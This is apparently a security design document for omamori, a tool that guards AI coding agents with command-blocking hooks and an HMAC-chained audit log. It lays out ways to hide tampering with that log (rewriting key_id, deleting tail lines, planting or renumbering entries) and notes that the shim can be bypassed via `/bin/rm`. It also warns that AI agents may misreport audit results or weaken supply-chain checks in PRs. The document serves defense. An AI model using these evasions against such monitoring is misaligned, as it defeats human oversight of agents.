**Why the walk is limited.** Every byte read past is time `hook-check` spends before it can print its deny, and a hook stopped by the host's timeout loses the deny — the failure the audit lock's bounded acquisition already exists to prevent. Measured on a release build against a copy of a four-month log: 63 MiB of two-byte lines, the costliest shape per byte, is read past in 1.3 s; 1 GiB of the same is refused in 1.3 s, and a single unbroken 1 GiB line in 0.07 s; peak memory stayed near 5 MB throughout, since the scan holds one chunk and keeps no line — the exception is the `entry_hash` of the entry it stops at, which it has to hold to chain onto, and which is 64 hex characters on anything omamori wrote. The longest line omamori wrote to that log was 46 KB, and the shim path records only a program name, so the limit is far from anything written in normal use — but it is a limit on bytes, not a guarantee about writers: an entry longer than 64 MiB (a local process feeding `hook-check` that much input, which is recorded in full) makes appends refuse until it is moved out of the log, and so does a log from before chain tracking (v0.7.0) holding more than 64 MiB of legacy entries and nothing else.

**What this does not change.** (1) `append()` does not authenticate the line it stops at. A line shaped like a supported chain entry (`chain_version`, `seq`, a non-empty `entry_hash`) is taken at its word, so a same-user attacker who can write one well-formed line can still lift a refusal or redirect the chain; `verify` reports that line as a break, or past a halt only counts it. Closing this would need the append path to authenticate the tail against the keyring. (2) `verify`'s verdicts do not move. It counts non-JSON and non-entry JSON as torn lines and keeps going, and it still fails closed on a legacy-shaped line after the chain has started and on a chain-shaped line whose fields do not check out; `append()` reading past such a line changes what the next entry links to, not what `verify` says about the line. A store carrying a planted unrecognized-`chain_version` entry reports exit 4 whatever follows it, unless the last `seq` stated at or after it — read as an unsigned 64-bit integer — is below the high-water mark, which is reported as truncation (exit 3, [#470](#truncation-detection-across-a-halt-470)); one carrying only non-chain content after its last entry reports intact (exit 0) with the torn lines counted. (3) The cost persists. The audit prune rewrites the head of the log and keeps its tail, so non-chain content stays until an operator removes it: within the limit every append pays up to the time above, and beyond it every append is refused.

### Sequence Numbers at the Representable Limit (#456)

`append()` reads the tail entry's `seq` to number the entry it is about to write. That number is **not authenticated** at this point: the append path checks that `entry_hash` is a non-empty string and never recomputes it, so a single hand-written line can put any `u64` there — no HMAC key required. `u64::MAX` has no successor, so the increment is checked and a supported-version tail at the limit is refused rather than incremented.

Whether a successor exists is decided from `seq` alone, and **before** the check on `entry_hash`'s shape. That order is load-bearing. Through `1.1.0` a malformed entry was answered by restarting the chain from genesis, which numbers the next entry `0` — so a line combining `seq: u64::MAX` with an unusable `entry_hash` would otherwise have taken the restart path and reached the same `seq: 0` outcome the refusal exists to prevent, without ever passing through the increment. Since #465 such a line is read past rather than restarted from, and the order still decides the verdict: the refusal fires on the number whatever the `entry_hash` looks like, including shapes that are not strings at all.

The refusal takes the same shape as the unrecognized-`chain_version` refusal above: `append()` returns an error naming the number it observed, `[audit] strict = true` blocks the triggering command as it does for any other unrecordable event, and the default non-strict mode turns it into a stderr warning that does not change the command's own block/allow decision (G-2). The message does not call the line tampered — nothing in this path authenticated it. Nor does it say who wrote the line: omamori will itself write a `u64::MAX` entry when handed a tail numbered one below, so the number establishes only that counting did not produce the history leading to it.

**What the refusal prevents.** Without it, the next entry is numbered `0` — that was the shipped behaviour before `[profile.release]` set `overflow-checks = true`, and the flag alone would only have converted it into a panic, which is a different wrong answer for a store that is intact. A `seq` of `0` against a populated high-water-mark takes the truncation-detection path: `append()` warns that the tail *may have been truncated* when nothing was removed, and `omamori audit verify` compares the same way. In the narrower case where the `.hwm` sidecar cannot be read as a mark (`HwmState::Unusable`), the wrapped value is written back as the new mark, lowering it to `0` and leaving later real truncation undetectable against it. **Which sidecar shapes actually reach that outcome is decided on the write side, not by how the read classified them** (measured on `8d51fe6`): a sidecar this process cannot read, a FIFO, a socket, and content that is not a plain integer are all replaced, because `write_hwm` publishes by `rename` and `rename` lands on all of them. Two do not: a **symlink**, refused by `write_hwm`'s explicit `reject_symlink` check before the publish — `rename` itself would succeed and replace the link, so the guard is what prevents it, not the syscall — and a **directory**, where `rename` fails with `EISDIR`. Since #490 the sentences `audit verify` prints say which of the two happened rather than asserting the reset unconditionally. Neither outcome requires the attacker to hold the HMAC key, which is what made this worth closing before 1.0 rather than documenting as residual.

**The other half of this root was closed separately, and has since been removed.** The post-prune high-water-mark recomputation in `retention.rs` trusted on-disk `seq` values the same way. `1.0.0` made it follow authenticated entries only ([#461](https://github.com/yottayoshida/omamori/issues/461)); a prune no longer recomputes the mark at all — see [The High-Water-Mark Across a Prune](#the-high-water-mark-across-a-prune-461-568) below. The other concern #461 named in that file, a prune that removed an unverifiable range leaving no trace of it, is [What a Prune Records About What It Removed](#what-a-prune-records-about-what-it-removed-461).

### The High-Water-Mark Across a Prune (#461, #568)

The high-water-mark records the highest `seq` written so far, and `omamori audit verify` compares the chain against it to detect a tail that has been removed. **A prune neither reads nor writes it.**

Nothing a prune does calls for a new mark. `append()` raises the mark to the `seq` of each entry it writes, whenever that `seq` is above it; a prune is started by that `append()`, once its entry is written; and it removes entries from the head of the log, so the end of the chain is wherever appends have left it — other appends may extend it while the prune runs, each raising the mark as it goes, and the prune changes neither. Where those writes succeeded, the mark as seen under the log's lock either equals the end of the chain — and recomputing it would write the same number — or stands above it, which is the state `append()` has just warned about and `audit verify` reports as exit 3. Where it failed — a symlink or a directory standing where the mark belongs, a directory that cannot be written to — `append()` has said so on stderr and the mark is whatever was there before; the recomputation this replaces wrote to the same path through the same function, a moment later.

**Through `1.2.2` a prune did recompute the mark, and that erased the report** ([#568](https://github.com/yottayoshida/omamori/issues/568)). It wrote the highest `seq` among the entries it kept — before `1.0.0` read straight out of the JSON, where one planted line put the mark wherever its author chose; from `1.0.0` the highest that authenticated against the key its own `key_id` names. This section said of it that lowering the mark "is what would hide a removal, and that is not reachable through this path, since the mark is a maximum". It was a maximum over what remained, not over what remained *and the mark already standing*. On a store whose tail had been removed, what remained ended below the mark, and the prune wrote the lower number. Measured on `1.2.2`, through the real entry point: a store whose chain ended at `seq` 997 under a mark of 2599 reported exit 3; 1,003 `hook-check` appends later the prune at `seq` 2000 removed 998 entries and wrote 2000 as the mark, and the same store reported exit 0, `chain_status: intact`, and nothing in `doctor`. The prune point recorded nothing either — the missing entries were never in the range it walked. With the mark left alone, that store reports exit 3, `truncated`, and `doctor`'s line.

**What this restores, and how far it reaches.** A store whose tail was removed reports exit 3 after a prune as it did before one. It does so **until the chain has grown back to the mark**: `append()` advances the mark only past it, so once as many entries have been appended as were removed, the end of the chain equals the mark again and nothing distinguishes the store from one that was never cut. Every append short of that warns `audit log tail may have been truncated` on stderr, and that warning is the only trace left afterwards. The limit belongs to the comparison, not to the prune, and it stands with or without one; what is closed here is the prune getting there first — it runs on the append that reaches a multiple of 1000 and, when it had entries to remove, reset the mark to that `seq`, however far below the mark the chain still was.

**A mark above the chain that nobody tampered with.** The mark is published with `sync_all` on the file and on its directory; the log line is flushed, not synced. A power loss can therefore keep a mark whose entry never reached the disk, and the store reports exit 3 until the chain has caught up — a true statement about the file, since an entry that was written is not in it, and a wrong one only about why. Through `1.2.2` the next prune cleared that state along with the tampered kind. It no longer does, and the same holds for a mark raised any other way: it stays where it is until the chain passes it, which is what a default install, where no prune runs, has always done.

**It was also most of what a prune cost.** The recomputation re-read every retained entry as a typed event and sorted them by `seq`. On 6.4 million entries (4.2 GB), removing 1,000, that was 9.3 to 10.0 s of a 14.4 to 15.0 s prune; without it the prune took 2.7 to 5.0 s (release build, three runs each, alternating). What remained — a prune reading and rewriting the whole log in place, on every append that reaches a multiple of 1000 — is the rest of [#568](https://github.com/yottayoshida/omamori/issues/568), and is taken up under [Audit Retention](#audit-retention-v072): the rewrite is now a copy published by rename, made outside the log's lock, about once a day.

**Another release pruning the same store** still recomputes the mark, and still lowers it. That is reachable on a machine where two installs take turns on one store; what is stated here is what this release's prune does.

**The two warnings that went with the recomputation are gone**: `failed to update audit high-water-mark after prune` and `audit high-water-mark left unchanged after prune`. The states they reported are still reported where they arise — a mark that cannot be written, by the `append()` that tried to advance it; a keyring that cannot be used, or a first kept entry that does not authenticate behind a range that walked clean, as `unchecked` in the prune's own record (next section). Whatever else is wrong with entries that are kept is the next `audit verify`'s to report, since they are still there.

**With no secret at all the prune does not run** ([#461](https://github.com/yottayoshida/omamori/issues/461)): `hmac_bytes` answers a `None` key with the fixed string `NO_HMAC_SECRET`, so the prune point standing where the removed entries used to be would carry a `target_hash` and an `entry_hash` any reader can reproduce — a prune-bind that binds nothing. Keeping the entries is the lesser loss, and the log says why it is growing.

Auto-prune is off by default (`retention_days = 0`), so none of this path runs in a default install.

**The other half of #461 is below.** A prune that removed a range containing entries the verifier could not have checked used to leave no record that it did; see the next section.

### What a Prune Records About What It Removed (#461)

`prune_point` used to carry an entry count and nothing else, so a store reporting exit 4 before a prune reported exit 0 after it: the fact that the log had ever held something unverifiable was gone with the entries. A prune now counts what the removed range would have cost the verifier and writes that count into the prune point's `rule_id`.

**The counts are the verifier's own findings ([#539](https://github.com/yottayoshida/omamori/issues/539), [#540](https://github.com/yottayoshida/omamori/issues/540)).** A prune walks the range with the loop `audit verify` runs — the same function, not a copy of it — from the head of the file, through the prune point already standing there, to the last line it removes. It then asks one more thing, of the first entry it keeps: does it follow the last removed line — and it takes "yes" only from an entry that authenticates, since an entry's `seq` and `prev_hash` say nothing while its hash does not hold. Through `1.2.2` a separate scan produced the counts with no key and no hashing, and the two described one log differently. An entry rewritten in place — exit 1, "may have been tampered with" — was removed without trace. A head that did not anchor went unnoticed. A range the scan could not get through, because an entry named a key the keyring did not hold, wrote the same all-zero record as a clean one. And a gap between the last removed entry and the first kept one was never looked at, though nothing can check it once a prune point stands between the two: after a prune, `audit verify` allows a gap there and checks only the prune-bind. The decision, and the smaller changes it was chosen over, are in [ADR-0015](docs/adr/0015-prune-findings-come-from-the-verifiers-own-walk.md).

`rule_id` is a member of both hash preimages (`HashableEvent` and `HashableEventV2`), so the record is covered by the prune point's own `entry_hash` — editing a count without the key breaks the chain at entry #0. It was chosen over a new field because a prune point stands at the **head of the file**: a new field is hash-coverage surface, hash-coverage surface is `chain_version`, and a prune point declaring a version an older release does not recognise makes that release report exit 4 at line 1, having verified nothing. The reasoning, and the shapes rejected along the way, are in [ADR-0010](docs/adr/0010-prune-findings-ride-an-already-hashed-field.md).

**What is counted:**

| Counter | Condition | What `verify` would have said |
|---|---|---|
| `unverifiable` | `chain_version` outside `SUPPORTED_CHAIN_VERSIONS` | exit 4 |
| `unprotected` | `key_id` is the unresolved sentinel **and** `entry_hash` is the no-key sentinel (#483's two-piece evidence), in an entry the walk reached | exit 2 |
| `legacy_splice` | an entry with no `chain_version` after the chain had started | exit 1 |
| `broken` | a link that does not hold: `prev_hash`/`seq` continuity between adjacent entries, the head's genesis or prune anchor, a prior prune point's prune-bind, or the first retained entry not following the last removed one | exit 1 |
| `hash_mismatch` | an entry whose `entry_hash` does not match its contents | exit 1 |
| `unchecked` | the check could not be completed. Inside the range: the walk halted on an entry naming a key the keyring does not hold, or the keyring could not be used at all — in which case, as in `audit verify`, no line is judged — and the rest was removed unexamined. At its end: the range walked clean but the first retained entry did not authenticate (its key or version halted the walk, its HMAC does not match, it carries none, or it is not an entry), so whether it follows the last removed line could not be established | exit 2, or the verdict that entry draws |
| `prior_lost` | a previous prune point's record could not be carried forward: that prune point did not authenticate against the key it names, or its record held a counter this build cannot read | — |

**What is not counted, and why it matters when reading a `0`:**

- **Anything behind the first stop.** The walk ends at a break, and past a halt it only tallies lines — exactly as `audit verify` does — so a range holding two faults records the first one. Through `1.2.2` the scan kept counting `unprotected` entries behind an HMAC mismatch it never looked at, and behind a prior prune point that had failed to authenticate; those later counts are no longer written.
- **The missing key itself.** `unchecked` says that the check stopped and what lay behind it was removed unexamined, which stays true. Which key was missing is not recorded: restoring it resolves that, and a permanent record of it would state a fault that no longer exists.
- **What `unchecked` would have been, had the check finished.** It is not a weaker finding than `hash_mismatch`; it is an unknown one. Whoever can rewrite an entry can also rename the key it names, and that turns what would have been `hash_mismatch` into `unchecked` — exactly as it turns exit 1 into exit 2 for `audit verify`, since `key_id` is an ordinary field of the log. The record is to be read the way `audit verify` asks a halt it cannot explain to be read: as possible tampering.
- **A `seq`/`prev_hash` break past a key-related halt** ([#470](#truncation-detection-across-a-halt-470)). `audit verify` and `doctor` report one beside the halt, from lines nothing authenticated. The record does not carry it.
- **What is wrong with the first retained entry itself.** That entry is walked for its link to the last removed line and nothing else. Its own HMAC, key and version are the next `audit verify`'s to report, because the entry is still there. What *is* recorded is that the link could not be established through it (`unchecked`) — otherwise a deletion at the end of the range could be hidden by making that one entry fail to authenticate until the prune had run, and then putting it back: the prune-bind is taken from the entry's `entry_hash` field, which such an edit need not touch, and nothing checks the link afterwards. There is no exception for a legacy line standing there: stripping `chain_version` from an entry makes it read as one, and a legacy line behind a prune point is what `audit verify` fails closed on in any case.
- **Torn lines**, and lines this build cannot parse into an `AuditEvent` — the verifier counts them and reaches no verdict on them.

Every counter but `unprotected` is `0` or `1` for one prune: `verify_chain` stops at the first break or halt, so there is one finding to write down — a single spliced line disturbs two adjacent pairs, and counting both would describe one line as two findings. They exceed `1` only by being carried across prunes. `unprotected` is a true count, because the verifier walks past those.

**What it costs.** The walk recomputes one HMAC per removed entry. It ran under the lock `append()` holds when it was introduced; since [ADR-0017](docs/adr/0017-a-prune-copies-outside-the-logs-lock.md) it runs before the prune takes that lock. Measured on a release build against 6.4 million signed entries of 656 bytes — the shape of a four-gigabyte store that had never been pruned — it is 3.6 µs per removed entry where the scan it replaced was 0.74 µs: 1.3 s more on a first prune removing 450,000 entries, 3 ms more on one removing 1,000. Both are small beside the prune itself, which copies everything it keeps each time it removes anything: 4.0 to 4.6 s on that store across three runs ([#568](https://github.com/yottayoshida/omamori/issues/568)). The removed range is read from the file a line at a time as it is walked, not held in memory. When this walk was introduced the prune also re-read every retained entry to recompute the high-water-mark, and took 14 to 20 s across fifteen runs with either build — a spread larger than what the walk adds; that recomputation is [gone](#the-high-water-mark-across-a-prune-461-568).

The record is carried across prunes — a prune discards the prune point in front of it along with the range it covered, so without this the trace would last exactly one prune — about a day on a busy log. It is carried **only from a prior prune point that authenticates against the key its own `key_id` names**; every other outcome increments `prior_lost` rather than silently reading, or silently dropping, an unverified record. The authentication is the walk's, not a second check beside it.

**A record written by another release.** `hash_mismatch` and `unchecked` did not exist through `1.2.2`. Releases `1.0.5` through `1.2.2` report a record holding either as one they cannot read, and say to upgrade; one of them pruning such a log carries nothing forward and counts `prior_lost`. That is reachable on a machine where two installs take turns on one store. In the other direction, a record holding a counter *this* build does not know is read as far as it can be: the counters it does know are reported, together with the fact that part of the record went unread, and the next prune carries those counters forward and counts the unread part as `prior_lost`. Through `1.2.2` one unknown counter discarded every count beside it. A record with a malformed part or a repeated key is still reported as unreadable and nothing else — there it is the counts themselves that cannot be trusted.

Reported by `audit verify` (before the verdict, so a halt cannot swallow it) and by `doctor`. Not part of `report --json`, which SEC-R2 fixes at eight fields. `chain_status` is unaffected: the links that remain really are intact, and this is a statement about entries that are gone.

### What "Unavailable" Means (#471, #487)

`omamori report --json` reports the chain's state as `chain_status`, and `omamori doctor` decides from the same value whether to raise a risk signal. One of its values, `unavailable`, used to absorb every failure the reporting path did not name — and `doctor` treats it as quiet, correctly, because it also covers *auditing is switched off* and *there is no log yet*.

Everything else that shared the bucket inherited that silence. A symlink planted on `audit.jsonl`, a symlink on the key, a key rotation that stopped between filing the old key and creating its replacement, an unreadable key, an unresolvable `HOME`: `omamori audit verify` reported each of them, and the two surfaces an operator watches habitually said nothing.

**The default is now inverted rather than patched.** Every failure the verifier can return was enumerated and given a destination:

| state | `chain_status` |
|---|---|
| auditing disabled | `unavailable` (quiet) |
| nothing ever written — no log, no high-water-mark, no key | `unavailable` (quiet) |
| `audit.jsonl` removed from a store that had one | `inaccessible` (`log_missing`) |
| active key removed from a store that holds entries | `inaccessible` (`active_key_missing`) |
| symlink or non-regular file at the audit log | `inaccessible` (`log_symlink` / `log_unreadable`) |
| symlink or non-regular file at the key | `inaccessible` (`secret_symlink` / `secret_unreadable`) |
| retired keys present, no active key (interrupted rotation) | `inaccessible` (`rotation_interrupted`) |
| `HOME` unset, empty or relative | `inaccessible` (`path_unresolved`) |
| log lock or mid-read I/O failure | `inaccessible` (`log_lock` / `log_read`) |
| key directory cannot be listed | `keyring_unusable` (unchanged, already loud) |

Only the first two are quiet, and they are the two where nothing has been prevented because nothing was there. **Quiet is decided by evidence, not by which errno arrived**: `audit.jsonl.hwm` is written by the first append and is not removed with the log, so a sidecar beside an absent log says the log existed. Without that check the two rows below it — a deleted log, and a deleted key on a store that already holds entries — sat in the quiet bucket, which is where an initial review found them. A failure introduced later inherits `inaccessible`, not silence.

**Exit codes are unchanged.** `audit verify` already reported cannot-verify (exit 2) for all of these; what changes is that `doctor` and `report` stop disagreeing with it.

`kind` is path-free and stable for machine consumers; `reason` carries the data directory and is not serialized, the same split `keyring_unusable` uses.

**Non-fatal keyring problems now reach `doctor` too.** A retired key file that cannot be read leaves the chain genuinely intact when nothing in the remaining log was signed with it — so this travels beside `chain_status` rather than changing it. It was previously printed by `verify` alone, which is the surface an operator consults after they already suspect something. Through 1.3.0 both surfaces still lost it whenever the verdict discarded the keyring — a log that could not be opened, or a key store judged unusable after the ring was read (an interrupted rotation, a missing or unreadable active key); it now travels with every verdict reached after the ring was read ([#509](https://github.com/yottayoshida/omamori/issues/509)). What the ring never looked at it cannot report: a symlinked secret stops before the ring is read, and a key directory that cannot be listed or an epoch record that states no epoch stops the ring before it opens any retired key — an unreadable retired key in such a store is reported once that fault is repaired.

### Truncation Detection Across a Halt (#470)

`omamori audit verify` stops authenticating at an entry it cannot check — one declaring a `chain_version` this binary does not recognize (#177 B1), or naming a `key_id` the keyring does not hold (#457). From that point on the remaining lines are counted, not trusted, because the `prev_hash` chain runs through an entry whose authenticity is unknown.

That halt used to take the tail-truncation check down with it. It should not have: comparing the chain's end against the high-water-mark needs no key, and the halt says nothing about whether lines are missing. The gap was reachable in two steps, both of which an attacker with write access to `audit.jsonl` already has:

1. Rewrite one entry's `key_id` to an epoch this store has no file for. `key_id` is an ordinary field of the log — no HMAC key is needed, and every hash on the line stays byte-for-byte intact.
2. Delete as many trailing lines as wanted.

Measured on v0.16.0 before the fix: exit 2, "cannot verify from entry #1", and no mention of the removal. Deleting the same lines *without* step 1 reported exit 3 and named the truncation. One edited string bought silence — and #457 had made that string a far cheaper trigger than forging a `chain_version`, which was the only route the earlier analysis considered.

**What changed.** The comparison and the write are now gated separately, by what each can honestly use:

- The **comparison** runs whatever halted, against the last `seq` *stated* by a line at or after the halting line — that line included, and unverified by definition. Only a stated value counts: a line that omits `seq`, or states one that does not read as an unsigned 64-bit integer, is reported at the position it should have occupied, and that number is one past the last verified entry, so using it as an end would compare the mark against the halt point instead of the file. When nothing at or after the halt states a `seq` there is no end and the comparison is skipped, which is what a future format that renames the field would produce. A key store that cannot be used halts before the first line; when the log holds no line at all there is nothing for that halt to skip past, and it is reported as a tail cut to nothing ([#509](https://github.com/yottayoshida/omamori/issues/509)). When the comparison does fire, `tail_truncated` outranks the halt on all three surfaces that render a verdict: `audit verify` exits 3 rather than 2 or 4, `report --json` reports `truncated`, and `doctor` prints the truncated line. Substituting one verdict for another was the point of provoking the halt, so leaving any surface behind would have left the substitution working there.
- The **write** still comes from the last *authenticated* `seq`, and still only from a run that halted nowhere. This half of #177 B1's judgement is unchanged and load-bearing: the mark is what every later run compares against, so an unauthenticated end must never become one. A halted run may therefore report that the mark is missing or unreadable, and will not repair either.

**Residual risk — the compared end is not authenticated.** An attacker who deletes the tail *and* renumbers the line the file then ends on, so its `seq` still reaches the mark, hides the removal again. Taking the last stated `seq` rather than the largest is what keeps the cost there: against a maximum, one planted line anywhere in the remainder would have answered for the end. That is strictly narrower than the state this replaced, where changing a single character was enough, but it is not equivalent to authentication and is not claimed to be.

**A second route costs the same one line and needs no renumbering.** Delete the tail and end the file on a line declaring a `chain_version` this binary does not recognize and stating no `seq` that reads as an unsigned 64-bit integer. Verification halts there, nothing at or after the halt states an end, the comparison is skipped, and the verdict is exit 4 with the removal unreported. That has held since #470 for such a line with no `seq`; since [#556](https://github.com/yottayoshida/omamori/issues/556) it holds too for one whose `seq` is a string or a negative number, which through `1.2.0` counted as a torn line and let the walk reach the mark, so the same file reported exit 3. The skip is the forward-compatibility rule above rather than an oversight — comparing the mark against the halt point instead would report truncation on a genuine log a newer release had extended — and exit 4 is not silence: `report`/`doctor` are non-quiet, and the operator guidance under Forward-Unknown Chain Versions (treat exit 4 on the latest release as possible tampering) applies. The `.hwm` sidecar itself remains plaintext and directly overwritable by a same-user attacker — the structural limitation recorded in the Defense Boundary Matrix, unchanged here.

**Structural continuity across the halt (#470, second half).** When `audit verify` stops because a key is unavailable — an entry naming a `key_id` the keyring does not hold, or a key store it could not use at all — a break in the `seq`/`prev_hash` continuity between two readable chain entries that follow is reported as its own finding, separately from the authenticated `broken_at`, and no exit code moves. The comparison starts at the halting entry itself, against what the walk had authenticated up to it, and continues pair by pair through the region. Like the high-water-mark comparison above it needs no key; unlike it, the fields it compares are the ones an attacker would rewrite, so **the finding is one-sided**: a break is evidence someone left one behind, and a clean result asserts nothing at all.

What it declines to compare across, and why each would otherwise report a break on a store nobody touched: a torn line; a legacy-shaped line; a line from a `chain_version` this binary does not recognize, wherever it sits; a line missing `seq`, `prev_hash` or `entry_hash`, or stating one of them with the wrong JSON type; a line stating `seq: 0`, which is what the head of a chain carries, what a prune point carries (the retained entry behind it keeps its original number, and the authenticated path skips the same two checks there), and what an append through `1.1.0` wrote when it restarted a chain mid-file; and a line carrying a hash longer than 128 bytes, which bounds what a hostile line can make the scan hold. **Planting any one of those suppresses the comparison over that point** — one line, unlike the `seq` rule above, which was chosen precisely so a single insertion would not do. Rewriting the region consistently passes it too, and so does writing it in the unprotected shape (`entry_hash` set to the `NO_HMAC_SECRET` sentinel), where the linkage check compares one sentinel against another. What the scan catches is a removal nobody tidied up after.

**Out of scope: a halt at an unrecognized `chain_version`.** There, what `seq` and `prev_hash` mean is the thing this binary does not know, so comparing them would report breaks on genuine logs from a newer format — the forward compatibility the halt exists to provide. A run that could compare nothing says so; one that compared and found the region consistent says nothing at all, since that result asserts nothing. The count itself is on `VerifyResult` for a Rust caller.

### Verify Information Disclosure Policy (v0.7.1+)

`omamori audit verify` is designed to be useful to the user while limiting information useful to an attacker:

| Information | Disclosed | Rationale |
|-------------|-----------|-----------|
| Entry count | Yes | Non-sensitive; needed for user to assess log completeness |
| Broken entry position (seq #) | Yes | Needed for investigation; without HMAC secret, position alone cannot repair chain |
| Expected hash value | **No** | Would allow targeted forgery if secret is also compromised |
| HMAC secret file path | **No** | Reduces attack surface; path is derivable from code but not explicitly provided |
| Chain structure (prev_hash linkage) | Via `--json` only | Machine consumers need full provenance for forensics/SIEM. HMAC protection means chain fields cannot be forged without secret |

**Recommendation**: Run `omamori audit verify` directly in a terminal, not through an AI agent. AI agents can read stdout and may misrepresent results to the user.

## Known Operational Caveats

### Layer 2 meta-pattern false-positives on developer workflows (v0.9.7–v0.10.3, resolved in v0.10.4)

**Resolved**: v0.10.4 removed the Phase 1A meta-pattern substring matching layer (25 entries: 18 path-based + 7 verb-based) that caused 5-12 false-positive blocks per day on legitimate developer workflows. The protection previously provided by meta-patterns is now covered by Phase 1B token-level detectors (env-var tampering, PATH override bypass), Phase 2 builtin rules (`omamori-*-block` for self-modification verbs), and `PROTECTED_FILE_PATTERNS` (Edit/Write tool gate). Commands like `git commit -m "fix config disable"`, `grep pattern ~/.claude/settings.json`, and `gh issue create --body "see audit.jsonl"` now pass through without false-positive blocks.

### Test-suite pollution of contributor `~/.claude/settings.json` (v0.9.7)

Running `cargo test` against omamori's own test suite on a machine that has Claude Code installed (i.e. a real `~/.claude/` directory exists) can leave dead entries in `~/.claude/settings.json` under `hooks.PreToolUse`. Affected entries point at temporary install paths under `$TMPDIR/omamori-install-*/hooks/claude-pretooluse.sh` that no longer exist after the test run cleans up. Bash tool invocations in Claude Code subsequently emit non-blocking errors per dead entry on every command. Filed as [#210](https://github.com/yottayoshida/omamori/issues/210) (closed not planned).

**Scope**: contributors only. Production install paths (`brew install omamori`, `cargo install omamori`, manual `omamori install --hooks`) all use the canonical `base_dir = ~/.omamori`, so registered command paths are permanent across runs and dedup works correctly. The accumulation is gated behind running `cargo test` on a machine with a real `~/.claude/` directory.

**Cause** (for contributors who want to understand the mechanism): seven test sites invoke `omamori install --hooks --base-dir /tmp/...` (six as a subprocess, one in-process) without overriding `HOME`. The child process's `merge_claude_settings` resolves `claude_home_dir()` from the developer's real `$HOME` and writes the test-only base_dir path into the developer's real `~/.claude/settings.json`. After test cleanup removes the base_dir, the entry's `command` path becomes a broken reference. Each test run adds another entry because the dedup logic in `is_omamori_owned_entry` keys on the current install_root and cannot recognize prior runs' base_dirs as owned.

**Manual cleanup** (sufficient for current contributor population — the maintainer):

```bash
cp ~/.claude/settings.json ~/.claude/settings.json.bak.$(date +%Y%m%d_%H%M%S)
jq '.hooks.PreToolUse |= map(select(.hooks[0].command | test("omamori-install-") | not))' \
  ~/.claude/settings.json > /tmp/settings.cleaned.json && \
  jq . /tmp/settings.cleaned.json > /dev/null && \
  mv /tmp/settings.cleaned.json ~/.claude/settings.json
```

This filter assumes the live entry's command path does not contain `omamori-install-` (i.e. is `~/.omamori/hooks/...` or similar canonical path).

**Why no automatic fix**: a full automated cleanup would require ~500 lines (test HOME isolation across 7 sites + dedup logic strengthening + warning UX + CI lint to prevent regression) for an issue with zero impact on production users and a one-line manual cleanup for contributors. The cost/value did not justify implementation in v0.9.7. If the contributor population grows or a related issue surfaces (e.g. [#206](https://github.com/yottayoshida/omamori/issues/206) OpenClaw hook coexistence touches the same identification logic), this can be reopened. See [#210 close comment](https://github.com/yottayoshida/omamori/issues/210#issuecomment-4350136214) for the full investigation log.

### Codex CLI sandbox constraints (v0.10.11+)

Codex CLI runs commands inside a [sandbox](https://developers.openai.com/codex/concepts/sandboxing) that restricts filesystem writes to the working directory and `/tmp` by default (`workspace-write` mode). This creates two structural limitations for omamori:

| Constraint | Root cause | Impact | Mitigation |
|------------|-----------|--------|------------|
| **Layer 1 PATH shim ineffective** | Codex spawns non-login shells — `~/.zshrc` is never sourced, so `~/.omamori/shim` is not in `$PATH` | Layer 1 interception does not fire. Commands like `rm -rf /` go directly to the system binary | Layer 2 hook (`hook-check --provider codex` via `~/.codex/hooks.json`) is unaffected and catches the same commands. Layer 1 is defense-in-depth; Layer 2 is the primary gate in Codex environments |
| **Audit log write fails (EPERM)** | `~/.local/share/omamori/audit.jsonl` is outside the sandbox's writable roots | `logger.append()` returns `PermissionDenied`. The audit chain has a gap for events that occur inside the sandbox | Block decisions are **not affected** — the hook returns "block" to the AI tool regardless of audit success (best-effort audit, SEC-7 invariant). omamori emits a stderr warning with sandbox-specific guidance when this occurs |

**Security impact**: None. Layer 2 hook protection is fully functional in Codex CLI. The PATH shim (Layer 1) is defense-in-depth that is already documented as bypassable via absolute paths (`/bin/rm`). Audit gaps mean `omamori audit show --action block` is incomplete for sandboxed sessions, but the block enforcement itself is intact.

**Workaround** (optional — enables audit recording inside sandbox): Add the omamori data directory to Codex's writable roots in `~/.codex/config.toml`:

```toml
[sandbox_workspace_write]
writable_roots = ["~/.local/share/omamori"]
```

See also: [ACCEPTANCE_TEST.md "Headless / Codex compatibility"](./ACCEPTANCE_TEST.md) for which acceptance test rows require non-sandboxed execution. Filed as [#271](https://github.com/yottayoshida/omamori/issues/271).

## AI-assisted Contribution Invariants (v0.9.3+)

omamori is developed with AI coding assistants (Claude Code / Codex). That
convenience creates an attack surface: an AI that subtly weakens supply-chain
defenses inside an otherwise innocent refactoring PR can bypass the product's
own philosophy.

These five invariants are **load-bearing**. A PR that removes or neutralizes
any of them SHOULD be rejected. If a future proposal argues for loosening one,
treat it as a security change (separate RFC, human review, not an AI-batched
cleanup).

**Enforcement state (v0.9.3 series)**: the invariants are introduced across
six PRs (PR1 policy -> PR6 release). Until the corresponding CI job listed
below is live, reviewers MUST enforce the rule manually. The `Intended CI
check` column describes the mechanism that becomes authoritative once v0.9.3
ships; before that, the column is a specification, not an existing guarantee.

| # | Invariant | Why it matters | Intended CI check (v0.9.3) |
|---|-----------|----------------|-----------------------------|
| 1 | `Cargo.lock` is tracked | `cargo install omamori --locked` must reproduce the exact dependency graph for consumers. An untracked lockfile makes release binaries non-reproducible and hides transitive-dep drift. | `invariants-check` job asserts `git ls-files Cargo.lock` is non-empty (added in PR2/PR3) |
| 2 | Every `uses:` in `.github/workflows/*.yml` is pinned to a 40-char SHA | Moving tags (`@v4`, `@main`) let a compromised action execute with our repo secrets (incl. `CARGO_REGISTRY_TOKEN`). SHA pinning shrinks this to SHA-1 collision difficulty. | `action-pin-check` regex match on `@[0-9a-f]{40}` (added in PR3) |
| 3 | `.gitignore` retains entries for `.claude/`, `investigation/`, `CLAUDE.local.md`, `target/`, `.env`, `.env.*` | These paths hold AI-agent context, private notes, and credentials. Removing an ignore rule risks accidental `git add` and subsequent crate/tarball inclusion. | `invariants-check` greps for required entries as fixed strings (added in PR3) |
| 4 | `Cargo.toml` has an `include = [...]` allowlist | Deny-by-default is the structural defense against "a stray tracked file leaks to crates.io". `exclude=` alone is reactive — it only blocks what you already thought of. | `invariants-check` parses `include=` array (added in PR3, populated in PR5) |
| 5 | CI jobs and release scripts always pass `--locked` to cargo | Without `--locked`, a fresh CI run can silently pick a newer transitive dep than the lockfile records, masking reproducibility bugs and dependency-confusion issues. | `pre-release-check.sh` runs `cargo ... --locked`; CI audit is manual review plus the `invariants-check` job (added in PR3) |

An AI-generated PR that proposes loosening any of these (e.g. "move
`Cargo.lock` to `.gitignore` for convenience", "pin at `@v4` instead of SHA",
"drop `--locked` to speed up CI") is a supply-chain regression, not a
